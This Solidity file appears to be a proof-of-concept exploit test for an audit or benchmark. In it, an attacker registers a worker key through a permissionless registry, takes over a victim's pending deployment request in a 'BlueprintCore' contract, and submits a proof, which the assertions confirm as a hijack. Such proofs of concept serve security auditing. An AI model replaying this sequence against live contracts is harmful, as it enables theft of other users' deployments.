// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);

        // Victim creates a public deployment request (no worker assigned yet).
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "https://server.example"
        );

        // Attacker registers a worker public key (permissionless registry).
        bool okKey = _bypass(
            "setWorkerPublicKey",
            address(blueprint),
            abi.encodeCall(BlueprintCore.setWorkerPublicKey, (bytes("attacker-pubkey")))
        );
        assertTrue(okKey, "worker key registration failed");

        // Attacker picks up the victim's pending deployment request.
        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(projectId, requestID);
        assertTrue(accepted, "attacker could not pick up deployment");

        // Attacker submits proof, finalizing hijack of the deployment.
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId, requestID, "attacker-proof");

        (BlueprintCore.Status status, address worker) =
            blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker is not the deployment worker");
        assertEq(uint256(status), uint256(BlueprintCore.Status.GeneratedProof), "proof not recorded");
    }
}

